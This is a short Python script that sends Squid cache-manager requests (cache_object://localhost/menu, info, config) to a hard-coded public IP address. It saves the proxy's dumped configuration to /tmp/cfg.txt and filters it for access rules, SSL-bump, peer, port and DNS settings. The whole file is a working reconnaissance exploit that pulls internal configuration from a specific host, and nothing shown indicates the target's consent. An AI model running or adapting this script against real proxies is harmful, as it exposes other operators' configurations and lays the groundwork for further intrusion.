import socket, time

IP0 = '52.49.32.208'

def mgr(what, host='localhost', timeout=15):
    try:
        s = socket.create_connection((IP0, 80), timeout=4)
        s.settimeout(timeout)
        s.sendall(('GET cache_object://%s/%s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' % (host, what, host)).encode())
        d = b''
        while True:
            x = s.recv(65536)
            if not x: break
            d += x
            if len(d) > 300000: break
        s.close()
        if b'\r\n\r\n' in d:
            return d.split(b'\r\n\r\n', 1)[1].decode('utf8', 'replace'), d.split(b'\r\n\r\n', 1)[0].decode('latin1', 'replace')
        return d.decode('utf8', 'replace'), ''
    except Exception as e:
        return 'ERR %s %s' % (type(e).__name__, str(e)[:80]), ''

for p in ['menu', 'info']:
    b, h = mgr(p)
    print('=== %s ===' % p)
    print(b[: (800 if p=='menu' else 1500)].replace('\r', ''))
    print('---end', len(b))

b, h = mgr('config')
open('/tmp/cfg.txt', 'w').write(b)
print('=== config len', len(b), 'hdr', h[:120].replace('\r', '|').replace('\n', '|'))
kw = ['http_port', 'https_port', 'acl ', 'http_access', 'cache_peer', 'never_direct', 'always_direct', 'cachemgr', 'ssl_bump', 'cache_dir', 'dns_nameservers', 'httpd_suppress_version_string', 'request_header', 'host_verify', 'uri_whitespace', 'via ']
lines = b.split('\n')
sel = [l.strip() for l in lines if any(k in l for k in kw)]
print('SEL n=%d' % len(sel))
print('cfg_saved /tmp/cfg.txt')
print('DONE')
